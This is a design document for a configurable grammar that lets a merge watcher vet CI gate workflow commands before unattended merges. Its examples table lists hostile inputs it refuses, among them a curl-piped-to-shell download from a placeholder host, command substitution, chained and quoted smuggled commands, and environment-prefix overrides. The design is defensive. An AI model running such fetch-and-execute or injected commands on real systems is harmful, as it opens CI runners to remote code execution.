# Design: gate workflow grammar

Issue: ChiefGyk3D/Strategic-Herding-of-IT-Tasks#186  
Status: design only. Nothing here is implemented. Human peer review is required before implementation.

## Problem and scope

The [merge watcher](../merge-watch.md) trusts its adapter's check results and can refuse changed protected files, but does not inspect the gate workflow. Add a conservative, configurable workflow grammar before an unattended merge. A refusal needs human review; acceptance does not prove CI is trustworthy or bind a check to a workflow identity. Forge protection remains authoritative at merge time.

The watcher is adapter based. The `shit` package imports no subprocess or network code; configuration reads go through the repository descriptor. The adapter is trusted to return complete, correct content for the requested repository, path and head. Shape checks cannot establish that a dishonest adapter told the truth.

## Gate files and adapter contract

Configure a bounded list of exact repository-relative gate workflow files. Validate unique paths like `protect_paths`, but reject directories and trailing slashes. No vendor, path or workflow name is built in. Absence disables the check for compatibility; an enabled empty or invalid list is a configuration error. Each gate file must be covered by `protect_paths` using its existing normalized, case-sensitive file and directory matching; protection must be enabled. Retain the existing built-in protection of configuration and watcher.

Add a read-only adapter operation taking repository, PR, path and pinned head as distinct arguments. Return exactly a JSON object with `head`, `path` and UTF-8 `content`; head and path must equal the request. Reject missing, extra, duplicate or wrongly typed fields, duplicate JSON keys at any depth, non-finite constants, mismatches, invalid encoding, NUL, failed calls and truncated or oversized answers. Use the existing deadline, process and response limits; specify a decoded-content cap below the 65536-byte response cap with room for JSON escaping, plus file-count, parser-depth and node caps. Oversized encoded responses refuse even when decoded content would fit. Exact caps and encoding need follow-up decisions. The adapter must read the immutable pinned head, not a working tree or default branch.

Check every configured workflow on every attempt, including unchanged files. The existing changed-file check, including both sides of renames and copies, refuses a protected change unless `--allow-gate-change HEAD` exactly matches the pinned head. That allowance does not bypass grammar or setup validation. An allowed changed workflow is still checked at that head; missing, deleted or unreadable files refuse. Head movement refuses and the merge adapter must atomically enforce the head pin.

## Proposed grammar

Parse a narrow workflow subset and inspect every executable `run` line. Interpreter names and no-value flags come from a reviewed finite configurable allowlist. Script paths are literal confined repository-relative paths, with no empty or traversal components; allow a leading `./`. A pinned script is a repository file at the supplied head covered by `protect_paths`; otherwise refuse. Arguments use bounded plain literal characters. No quotes, expansion, continuation, control operators or wrappers are accepted. Blank and comment-only lines may pass; every unrecognized line refuses.

| Example | Decision | Reason |
| --- | --- | --- |
| `python3 scripts/check.py` | Accept if configured and protected | Literal interpreter and pinned repository script. |
| `bash -e scripts/check.sh` | Accept if interpreter and flag are allowed and script protected | A no-value flag does not supply code. |
| `sudo apt-get update -qq && sudo apt-get install -y python3` | Accept only with exact setup attestation | A narrow package-manager exception, not general shell chaining. |
| `python3 -c pass` | Refuse | Inline code is not a protected script. |
| `python3 scripts/check.py; other` | Refuse | A second command is outside the grammar. |
| `python3 scripts/check.py "x; other"` | Refuse | Quotes can conceal command structure. |
| `python3 scripts/check.py | other` or `python3 scripts/check.py > output` | Refuse | Pipes and redirects add unexamined behavior. |
| `python3 scripts/check.py $(other)` | Refuse | Command substitution executes another command. |
| `PYTHONPATH=other python3 scripts/check.py` | Refuse | Environment prefixes can change interpreter or loader behavior. |
| `curl example.invalid/install | sh` | Refuse | Downloaded code piped to a shell is outside the pinned-script shape. |
| `sudo apt-get install -o option package` | Refuse even if attested | The option can change package-manager behavior. |
| `sudo apt-get install ./package.deb` | Refuse even if attested | A path or repository file is not a plain package name. |

Refuse nonempty workflow, job or step `env` mappings in checked execution scope initially, so loader or interpreter overrides cannot evade the command rule. Do not infer a safe shell or working directory from an unknown runner. Accept only explicit supported literal settings whose semantics can be established; otherwise refuse. Fix the exact YAML subset, accepted shells and interpreter flags with fixtures before implementation. This design does not recursively parse script bodies.

## Setup-line attestation and refusal

For #159, propose a repeatable operator allowance paired with the exact pinned head, analogous to `--allow-gate-change HEAD`. Each line must itself pass a finite setup grammar: one or more parts joined by exactly ` && `; each part is optional `sudo`, then `apt` or `apt-get`, then `update` or `install`; only `-y`, `-q`, `-qq`, `--yes`, `--quiet` and `--no-install-recommends` are allowed. Update takes no package names; install requires plain lowercase package names, without paths, local package files or script suffixes. Refuse other flags, assignments, colons, quotes, expansions, line breaks and extra words.

The operator line must equal an entire workflow command line at that head, including whitespace: no prefix, normalization, wildcard or whole-step exemption. It applies only to that line, never scripts or other lines. Invalid allowances are usage errors; an unmatched allowance cannot make a different line pass. Packages can execute code in CI, so attestation does not establish package safety. This narrow exception is safer than loosening the general grammar or skipping setup steps, which could conceal unrelated commands.

For #145, use fixed, content-free refusal messages with a class selected from a fixed enumeration. For example: `gate workflow refused: shell syntax; supported shapes: interpreter and protected script, or attested package-manager setup line; needs a human`. Other fixed classes include workflow shape, expression, unprotected script and unsupported command. Never print workflow text, arbitrary paths, parser errors, rejected arguments or adapter output. Document both shapes, examples, exact-head allowances, exit behavior and human review in the watcher documentation. Preserve existing exit meanings; decide whether to reuse the human-needed code or allocate a distinct refusal code before implementation. Refusal is never success.

## Hostile input and limits

Reject duplicate YAML keys, anchors and aliases, unsupported tags, excessive depth or nodes, invalid encoding and malformed or ambiguous YAML. Parser failure or incomplete traversal always refuses, never means no commands. Block scalars are common for `run`: accept only a defined literal scalar whose complete decoded lines are inspected; refuse folded scalars, multiline plain or quoted scalars, and ambiguous forms until specified. YAML parsing and shell checks are separate; never rely on raw substring searches.

Reject expression syntax anywhere that can affect execution, including command text, environment, shell, working directory and conditions. Initially refuse matrix strategies and matrix-derived values because static inspection cannot establish every expansion. Refuse reusable workflow calls and all action `uses` steps, including composite actions, until transitive behavior and pinning have a separate design. Unknown executable-bearing keys, odd shapes or unaccounted steps refuse. Accept metadata only under a documented strict schema so traversal cannot silently skip executable content.

The watcher does not execute or evaluate workflows, expressions, shell, scripts, actions or package installs. It does not resolve imports, package contents, generated files, runner state, network access or script side effects. A protected script can itself do arbitrary work; protected bytes and a constrained workflow line do not establish safety. This design does not close the status-to-merge race or replace forge-side required checks and review rules. Adapter and administrative configuration remain trust boundaries.

## Staged follow-up issues

Each stage needs its own issue and board card after review; sizes are estimates and issue numbers are unassigned. For every guard below, remove or weaken it in an isolated test copy and show its targeted negative test fails; retain no weakened implementation.

| Stage | Size | Work and required tests |
| --- | --- | --- |
| 1 | S | Specify configuration, caps, schema, shells and flags. Test invalid, duplicate and unsafe paths, missing protection coverage and disabled compatibility; remove coverage validation to prove refusal. |
| 2 | M | Add pinned read-only adapter operation. Test wrong head/path, missing/extra/duplicate keys, invalid UTF-8, caps, failures and timeouts; individually weaken bindings and bounds to prove tests bite. |
| 3 | L | Implement bounded YAML traversal and grammar. Test table cases, anchors, aliases, duplicate keys, scalar forms, expressions, matrix, actions, reusable calls, environment, unknown shapes and malformed documents; remove each relevant guard and observe its negative test fail. |
| 4 | M | Add exact-head, exact-line setup attestation and file protection integration. Test whitespace and prefix mismatches, disallowed flags and paths, changed and unchanged workflows, rename/copy, wrong head and interaction with gate-change allowance; individually bypass matching, setup validation and protection to prove tests fail. |
| 5 | S | Add fixed refusal messages and operator docs. Test fixed classes, no workflow or adapter text in output, exit codes and links; inject a marker and remove sanitization to prove the privacy test bites. Fake-adapter end-to-end tests assert no merge call after every refusal and a pinned merge only after all checks pass. |

## Open points and parity

Exact adapter encoding and caps, parser dependency and safe configuration, supported workflow schema, shell and flag allowlists, and refusal exit code remain to be chosen and reviewed. The current watcher does not establish workflow identity for a check; none is assumed here. Network access was unavailable to inspect issue discussions or file a companion issue. The companion already has a workflow grammar and setup-line attestation; the configurable adapter contract and content-free refusal are candidates for parity review there. File or link a companion issue before that follow-up; no issue number is available in this offline task.
